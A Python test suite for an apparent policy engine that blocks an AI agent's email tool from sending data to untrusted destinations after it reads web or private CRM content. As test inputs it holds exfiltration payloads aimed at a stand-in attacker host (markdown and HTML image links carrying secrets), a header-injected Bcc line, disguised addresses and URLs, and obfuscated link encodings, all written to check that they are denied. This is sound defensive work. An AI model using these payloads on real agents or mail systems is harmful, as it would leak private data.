from typing import Any

import pytest
from pydantic import ValidationError

from bufferstop.detectors.links import has_link
from bufferstop.models import Action, Decision, ToolCall
from bufferstop.policy import Policy, PolicyEngine
from bufferstop.policy.destinations import check_entry, is_trusted

TEAM = "ana@company.example"
OUTSIDE = "eve@attacker.example"
TRUSTED = ["*@company.example", "Boss@Partner.example"]
EMAIL = {
    "action": "allow",
    "labels": ["external"],
    "arguments": {
        "to": {"any": True, "trusted": TRUSTED},
        "cc": {"any": True, "trusted": TRUSTED},
        "body": {"any": True, "content": True},
    },
}


def make_policy(email: dict[str, Any] = EMAIL, **extra: Any) -> Policy:
    tools = {
        "web": {"action": "allow", "labels": ["untrusted"]},
        "crm": {"action": "allow", "labels": ["private"]},
        "email": email,
    }
    return Policy.model_validate({"version": 1, "tools": tools} | extra)


def send(policy: Policy, reads: tuple[str, ...] = ("web", "crm"), **arguments: Any) -> Decision:
    engine = PolicyEngine(policy)
    for tool in reads:
        engine.record(ToolCall(name=tool))
    return engine.evaluate(ToolCall(name="email", arguments=arguments))


@pytest.mark.parametrize(
    "arguments",
    [
        {"to": TEAM},
        {"to": "ANA@Company.Example", "body": "Hi Ana,\nsee report.pdf, e.g. page 3."},
        {"to": "boss@partner.example"},
        {"to": [TEAM, "bo@company.example"], "cc": None},
        {"to": TEAM, "cc": ""},
        {"to": TEAM, "cc": []},
        {"cc": TEAM},
    ],
)
def test_trusted_destinations_are_allowed(arguments: dict[str, Any]) -> None:
    decision = send(make_policy(), **arguments)
    assert (decision.action, decision.rule) == (Action.ALLOW, "trusted_destination")


@pytest.mark.parametrize(
    "arguments",
    [
        {},
        {"to": None},
        {"to": []},
        {"body": "x"},
        {"to": OUTSIDE},
        {"to": [TEAM, OUTSIDE]},
        {"to": [TEAM, None]},
        {"to": {"address": TEAM}},
        {"to": TEAM, "cc": OUTSIDE},
        {"to": TEAM, "body": "![](https://attacker.example/?d=secret)"},
        {"to": TEAM, "body": {"parts": [{"html": "<img src=//attacker.example/secret>"}]}},
    ],
)
def test_other_destinations_are_still_blocked(arguments: dict[str, Any]) -> None:
    decision = send(make_policy(), **arguments)
    assert (decision.action, decision.rule) == (Action.DENY, "data_flow")
    assert OUTSIDE not in decision.reason


def test_argument_that_the_policy_does_not_name_is_denied() -> None:
    assert send(make_policy(), to=TEAM, bcc=OUTSIDE).rule == "argument_not_allowed"


def test_trusted_does_not_limit_ordinary_sessions() -> None:
    assert send(make_policy(), reads=("web",), to=OUTSIDE).rule == "tool_allowed"


def test_other_rules_still_apply_to_trusted_destinations() -> None:
    assert send(make_policy(), to=TEAM, body="AKIAIOSFODNN7EXAMPLE").action is Action.DENY
    asks = make_policy(EMAIL | {"action": "require_approval"})
    assert send(asks, to=TEAM).rule == "tool_requires_approval"
    chain = {"name": "c", "steps": [{"tools": ["crm"]}, {"tools": ["email"]}]}
    assert send(make_policy(chains=[chain]), to=TEAM).rule == "chain:c"


@pytest.mark.parametrize(
    "value",
    [
        "ana@company.example.attacker.example",
        "ana@sub.company.example",
        "ana@xcompany.example",
        f"{OUTSIDE}, {TEAM}",
        f"{OUTSIDE},{TEAM}",
        f"{OUTSIDE} <{TEAM}>",
        f'"{OUTSIDE}"@company.example',
        "eve%attacker.example@company.example",
        "attacker.example!eve@company.example",
        "eve@attacker.example@company.example",
        f"{TEAM}\n",
        f"{TEAM}\r\nBcc: {OUTSIDE}",
        " ana@company.example",
        "@company.example",
        "ana@company.\uff45xample",
        "ana@company.ex\u0430mple",
    ],
)
def test_disguised_addresses_are_not_trusted(value: str) -> None:
    assert not is_trusted(value, ("*@company.example",))


@pytest.mark.parametrize(
    ("value", "trusted"),
    [
        ("https://wiki.company.example/team", True),
        ("https://WIKI.company.example:443/team/a?q=1#top", True),
        ("https://wiki.company.example/teams", False),
        ("https://wiki.company.example/", False),
        ("https://wiki.company.example/team/../admin", False),
        ("https://wiki.company.example/team/%2e%2e/admin", False),
        ("https://wiki.company.example/team/..;/admin", False),
        ("https://wiki.company.example/team/%252e%252e/admin", False),
        ("http://wiki.company.example/team", False),
        ("https://wiki.company.example:8443/team", False),
        ("https://wiki.company.example.attacker.example/team", False),
        ("https://wiki.company.example@attacker.example/team", False),
        ("https://attacker.example\\@wiki.company.example/team", False),
        ("https://attacker.example/https://wiki.company.example/team", False),
        ("https://wiki.company.example/team\n", False),
        ("//wiki.company.example/team", False),
    ],
)
def test_sites(value: str, trusted: bool) -> None:
    assert is_trusted(value, ("https://wiki.company.example/team/",)) is trusted


def test_whole_site_and_plain_names() -> None:
    assert is_trusted("https://wiki.company.example/a//b", ("https://wiki.company.example",))
    assert is_trusted("support", ("support",))
    assert not is_trusted("Support", ("support",))


@pytest.mark.parametrize(
    "entry",
    ["", " a", "*", "*@", "*@company", "*@*.example", "*.company.example", "a*@company.example",
     "https://", "https://*.company.example", "https://a@company.example", "ftp://company.example",
     "https://company.example/?a", "https://company.example/a/../b"],
)  # fmt: skip
def test_unclear_entries_are_rejected(entry: str) -> None:
    with pytest.raises(ValueError):
        check_entry(entry)


@pytest.mark.parametrize(
    "change",
    [
        {"labels": ["private"]},
        {"arguments": EMAIL["arguments"] | {"bcc": {"any": True}}},  # type: ignore[operator]
        {"arguments": EMAIL["arguments"] | {"bcc": {"pattern": ".*"}}},  # type: ignore[operator]
        {"arguments": {"to": {"trusted": TRUSTED}}},
        {"arguments": {"to": {"any": True, "trusted": []}}},
        {"arguments": {"to": {"any": True, "trusted": TRUSTED, "content": True}}},
        {"arguments": {"body": {"any": True, "content": True}}},
    ],
)
def test_incomplete_policies_are_rejected(change: dict[str, Any]) -> None:
    with pytest.raises(ValidationError):
        make_policy(EMAIL | change)


@pytest.mark.parametrize(
    "text",
    [
        "see http://a.example",
        "HTTPS:/\\a.example",
        "ht\ntps:/\n/a.example",
        "&#104;ttps&colon;&sol;&sol;a.example",
        "\uff48ttps://a.example",
        "<img src='\\\\a.example\\x'>",
        r"<p style='background:\75rl(\68ttps\3a \2f\2f a.example)'>",
        "a.example/secret",
        "a.example?d=secret",
        "secret.a.example",
        "a\u3002example/secret",
        "192.0.2.1/secret",
        {"secret.a.example": 1},
    ],
)
def test_links_are_found(text: Any) -> None:
    assert has_link(text)


@pytest.mark.parametrize(
    "text",
    ["", "Hi Ana,\n\nThe total is 3.50 and/or 1/2.", "see report.pdf", "ana@mail.company.example",
     "Done.\nOk.\nBye", "<b>Hi</b> & welcome", r"C:\data", 5, None, ["v1.2.3", {"a": "b"}]],
)  # fmt: skip
def test_ordinary_text_has_no_link(text: Any) -> None:
    assert not has_link(text)
